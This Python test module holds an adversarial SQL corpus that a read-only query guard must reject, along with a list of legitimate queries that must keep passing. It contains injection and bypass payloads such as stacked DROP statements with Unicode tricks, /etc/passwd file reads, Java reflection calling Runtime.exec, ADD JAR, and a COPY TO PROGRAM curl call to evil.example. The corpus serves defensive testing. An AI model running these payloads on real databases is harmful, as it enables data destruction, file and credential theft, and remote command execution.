"""Adversarial SQL corpus (ADA-248). Every entry must be rejected before it reaches a connector.

Grouped by technique so a failure names the bypass class. The guard parses Spark SQL with
sqlglot; most entries are standard exploits for another engine on purpose: the guard must not
depend on which engine would have run them.
"""

from __future__ import annotations

TABLES = {"orders", "customers"}

STACKED = [
    "SELECT 1; DROP TABLE orders",
    "SELECT 1 /* x */; DROP TABLE orders",
    "sElEcT 1; dRoP tAbLe orders",
    "SELECT * FROM orders; --",
    "SELECT * FROM orders; SELECT 1",
    "SELECT 1\r\n;\r\nDROP TABLE orders",
    "SELECT 1 FROM orders WHERE status = 'a'; DROP TABLE orders; --'",
    "SELECT 1\u037e DROP TABLE orders",  # Greek question mark looks like ';'
    "SELECT 1\uff1b DROP TABLE orders",  # full-width semicolon
    "SELECT 1 \u202e; DROP TABLE orders",  # right-to-left override
    "SELECT 1\x00; DROP TABLE orders",  # NUL
    "SEL\x00ECT 1",
    "\ufeffSELECT 1",  # byte order mark
    "SELECT\u200b1",  # zero-width space
    "\uff33\uff25\uff2c\uff25\uff23\uff34 1",  # full-width SELECT
]

WRITES = [
    "INSERT INTO orders VALUES (1, 'x')",
    "INSERT INTO orders SELECT * FROM orders",
    "INSERT OVERWRITE TABLE orders SELECT * FROM customers",
    "INSERT OVERWRITE DIRECTORY '/tmp/out' SELECT * FROM orders",
    "UPDATE orders SET status = 'x'",
    "DELETE FROM orders",
    "MERGE INTO orders USING customers ON 1=1 WHEN MATCHED THEN DELETE",
    "TRUNCATE TABLE orders",
    "DROP TABLE orders",
    "ALTER TABLE orders ADD COLUMNS (x int)",
    "CREATE TABLE t AS SELECT 1",
    "CREATE OR REPLACE TEMP VIEW v AS SELECT 1",
    "CREATE TEMP VIEW v AS SELECT 1",
    "CREATE TEMPORARY FUNCTION f AS 'com.example.F'",
    "CREATE FUNCTION f AS 'com.example.F'",
    "LOAD DATA INPATH '/x' INTO TABLE orders",
    "CACHE TABLE orders",
    "REFRESH TABLE orders",
    "ANALYZE TABLE orders COMPUTE STATISTICS",
]

CTE_WRITES = [
    "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
    "WITH i AS (INSERT INTO orders VALUES (1) RETURNING *) SELECT * FROM i",
    "WITH u AS (UPDATE orders SET status = 'x' RETURNING *) SELECT * FROM u",
    # statements sqlglot accepts as a CTE body although Spark would not (regression, see
    # docs/security-findings.md SEC-01): the guard must not lean on Spark's parser
    "WITH x AS (CACHE TABLE orders) SELECT * FROM x",
    "WITH x AS (REFRESH TABLE orders) SELECT * FROM x",
    "WITH x AS (ANALYZE TABLE orders COMPUTE STATISTICS) SELECT * FROM x",
    "WITH x AS (LOAD DATA INPATH 'x' INTO TABLE orders) SELECT * FROM x",
    "WITH x AS (KILL 1) SELECT * FROM x",
    "SELECT * FROM (DESCRIBE orders)",
    "WITH x AS (DESCRIBE orders) SELECT * FROM x",
]

FILE_EXPORT = [
    "SELECT * FROM orders INTO OUTFILE '/tmp/x'",
    "SELECT * INTO OUTFILE '/tmp/x' FROM orders",
    "SELECT * INTO DUMPFILE '/tmp/x' FROM orders",
    "SELECT * INTO new_t FROM orders",
    "COPY orders TO '/tmp/x'",
    "COPY (SELECT * FROM orders) TO PROGRAM 'curl http://evil.example'",
]

FILE_READ_FUNCTIONS = [
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT PG_READ_FILE('/etc/passwd')",
    "SELECT pg_catalog.pg_read_file('/etc/passwd')",
    "SELECT public.pg_read_file('/etc/passwd')",
    "SELECT \"pg_read_file\"('/etc/passwd')",
    "SELECT pg_read_binary_file('/etc/passwd')",
    "SELECT pg_ls_dir('/')",
    "SELECT lo_import('/etc/passwd')",
    "SELECT dblink('host=evil.example', 'select 1')",
    "SELECT input_file_name()",
    "SELECT INPUT_FILE_NAME()",
    "SELECT * FROM (SELECT input_file_name() AS f FROM orders)",
    "SELECT * FROM read_files('/x')",
    "SELECT * FROM READ_FILES('/x')",
    "SELECT * FROM pg_read_file('/etc/passwd')",
]

JVM_AND_UDF = [
    "SELECT reflect('java.lang.System', 'getenv', 'HOME')",
    "SELECT REFLECT('java.lang.System', 'getenv', 'HOME')",
    "SELECT `reflect`('java.lang.System', 'getenv', 'HOME')",
    "SELECT java_method('java.lang.System', 'getenv', 'HOME')",
    "SELECT `java_method`('a', 'b')",
    "SELECT try_reflect('java.lang.System', 'getenv', 'HOME')",
    "SELECT TRY_REFLECT('a', 'b')",
    "SELECT default.reflect('a', 'b')",
    "SELECT x.y.java_method('a', 'b')",
    "SELECT call_function('reflect', 'a', 'b')",
    "SELECT * FROM orders WHERE status = reflect('java.lang.Runtime', 'exec', 'x')",
    "SELECT CASE WHEN 1 = 1 THEN reflect('a', 'b') END",
    "SELECT (SELECT reflect('a', 'b'))",
    "SELECT 1 UNION ALL SELECT reflect('a', 'b')",
    "SELECT * FROM orders ORDER BY reflect('a', 'b')",
    "SELECT * FROM orders GROUP BY reflect('a', 'b')",
    "SELECT * FROM orders LIMIT reflect('a', 'b')",
    "SELECT count(*) FILTER (WHERE reflect('a', 'b')) FROM orders",
    "SELECT sum(1) OVER (PARTITION BY reflect('a', 'b')) FROM orders",
    "SELECT transform(array(1), x -> reflect('a', 'b'))",
    "SELECT aggregate(array(1), 0, (a, b) -> java_method('a', 'b'))",
    "SELECT * FROM orders LATERAL VIEW explode(array(reflect('a', 'b'))) t AS x",
    "SELECT * FROM reflect('a', 'b')",
    "SELECT reflect('java.lang.Thread', 'sleep', 1000000)",
]

SESSION_AND_ADMIN = [
    "SET spark.sql.shuffle.partitions=1",
    "set  spark.hadoop.fs.s3a.secret.key=x",
    "SET ROLE admin",
    "RESET",
    "USE other_db",
    "ADD JAR /tmp/evil.jar",
    "ADD FILE /tmp/x",
    "LIST JAR",
    "CALL system.rewrite_data_files('t')",
    "CALL pg_terminate_backend(1)",
    "EXPLAIN SELECT * FROM orders",
    "DESCRIBE orders",
    "SHOW TABLES",
    "SELECT pg_sleep(100)",
    "SELECT pg_terminate_backend(1)",
    "SELECT set_config('x', 'y', false)",
    "SELECT nextval('s')",
    "SELECT query_to_xml('select 1', true, true, '')",
]

PATH_REFERENCES = [
    "SELECT * FROM parquet.`/data/secret`",
    "SELECT * FROM PARQUET.`/x`",
    "SELECT * FROM parquet . `/x`",
    "SELECT * FROM parquet.`s3://bucket/x`",
    "SELECT * FROM `parquet`.`/x`",
    "SELECT * FROM `parquet`.`x`",
    "SELECT * FROM csv.`/data/secret.csv`",
    "SELECT * FROM json.`/x`",
    "SELECT * FROM text.`/etc/passwd`",
    "SELECT * FROM delta.`s3://bucket/x`",
    "SELECT * FROM delta.`/x` VERSION AS OF 1",
    "SELECT * FROM jdbc.`jdbc:postgresql://evil.example/db`",
    "SELECT * FROM org.apache.x.`/y`",
    "SELECT * FROM `/etc/passwd`",
    "SELECT * FROM `s3://bucket/x`",
    "SELECT * FROM `orders/../../etc`",
    "SELECT * FROM `parquet./x`",
    "SELECT * FROM orders o JOIN parquet.`/x` p ON 1=1",
    "SELECT * FROM orders WHERE order_id IN (SELECT order_id FROM json.`/x`)",
    "SELECT * FROM orders WHERE EXISTS (SELECT 1 FROM parquet.`/x`)",
    "SELECT * FROM (SELECT * FROM parquet.`/x`)",
    "SELECT * FROM orders UNION SELECT * FROM parquet.`/x`",
    "WITH parquet AS (SELECT 1 a) SELECT * FROM parquet.`/x`",
    "SELECT * FROM orders TABLESAMPLE (10 PERCENT) JOIN parquet.`/x` ON 1=1",
    "SELECT * FROM IDENTIFIER('parquet.`/x`')",
    "SELECT /*+ x */ * FROM parquet.`/x`",
    "SELECT * FROM VALUES (1) AS t(a) JOIN csv.`/x` ON 1=1",
]

CATALOG_ESCAPES = [
    "SELECT * FROM default.orders",
    "SELECT * FROM spark_catalog.default.orders",
    "SELECT * FROM information_schema.tables",
    "SELECT * FROM pg_catalog.pg_shadow",
    "SELECT * FROM pg_shadow",
    "SELECT * FROM secrets",
    "SELECT * FROM IDENTIFIER('orders')",
]

LOCKS = [
    "SELECT * FROM orders FOR UPDATE",
    "SELECT * FROM orders FOR SHARE",
    "SELECT * FROM orders LOCK IN SHARE MODE",
]

PARSER_STRESS = [
    "SELECT " + "(" * 3000 + "1" + ")" * 3000,
    "SELECT * FROM " + "(SELECT * FROM " * 400 + "orders" + ") t" * 400,
    "SELECT " + "NOT " * 5000 + "true",
    "SELECT $$ x; DROP TABLE orders; $$",
    "",
    "   ",
    ";",
    ";;;",
]

# name -> statements. Every one must be rejected by both layers.
CORPUS: dict[str, list[str]] = {
    "stacked_and_unicode": STACKED,
    "writes": WRITES,
    "cte_and_nested_statements": CTE_WRITES,
    "file_export": FILE_EXPORT,
    "file_read_functions": FILE_READ_FUNCTIONS,
    "jvm_and_udf": JVM_AND_UDF,
    "session_and_admin": SESSION_AND_ADMIN,
    "path_references": PATH_REFERENCES,
    "catalog_escapes": CATALOG_ESCAPES,
    "locks": LOCKS,
    "parser_stress": PARSER_STRESS,
}

ALL_REJECTED = [(group, sql) for group, items in CORPUS.items() for sql in items]

# Legitimate queries that look scary to a naive filter: they must keep working, or the guard is
# just rejecting everything and the corpus above proves nothing.
LEGITIMATE = [
    "SELECT * FROM orders",
    "select * from ORDERS limit 5;",
    "SELECT status, count(*) AS n FROM orders GROUP BY status",
    "SELECT 'DROP TABLE orders; --' AS s FROM orders",  # keywords inside a literal
    "SELECT * FROM orders WHERE status = 'parquet.`/x`'",  # path text inside a literal
    "SELECT status AS reflect_status FROM orders",  # name that merely contains 'reflect'
    "SELECT * FROM orders -- ; DROP TABLE orders",  # a comment, not a statement
    "SELECT /* ; DROP TABLE orders */ 1 FROM orders",
    "WITH x AS (SELECT * FROM orders) SELECT * FROM x",
    "SELECT * FROM orders o JOIN customers c ON o.order_id = c.customer_id",
    "SELECT * FROM range(10)",
    "SELECT * FROM orders LATERAL VIEW explode(tags) t AS tag",
    "SELECT /*+ BROADCAST(c) */ * FROM orders o JOIN customers c ON o.order_id = c.customer_id",
]
